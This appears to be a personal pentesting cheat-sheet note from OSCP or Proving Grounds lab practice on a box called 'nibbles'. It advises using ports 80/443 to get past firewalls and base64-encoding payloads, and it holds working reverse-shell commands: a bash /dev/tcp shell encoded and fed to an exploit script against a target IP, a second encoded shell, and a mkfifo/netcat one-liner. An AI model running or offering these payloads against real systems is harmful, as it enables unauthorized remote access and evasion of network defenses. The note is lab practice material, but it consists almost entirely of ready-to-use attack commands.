while using rev shell, use 80 or 443 as oscp boxes have firewalls. and use encoding for quotes safety

──(prim30p㉿prim30p)-[~/Desktop/pgboxes/nibbles]
└─$ echo "bash -i >& /dev/tcp/192.168.45.240/80 0>&1" | base64
YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjQ1LjI0MC84MCAwPiYxCg==
                                                                                           
┌──(prim30p㉿prim30p)-[~/Desktop/pgboxes/nibbles]
└─$ python3 50847.py -i 192.168.193.47 -p 5437 -c "echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjQ1LjI0MC84MCAwPiYxCg== | base64 -d | bash"



echo L2Jpbi9zaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjQ1LjI0NS84MCAwPiYx  | base64 -d | bash

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|bash -i 2>&1|nc 192.168.45 <port> >/tmp/f
```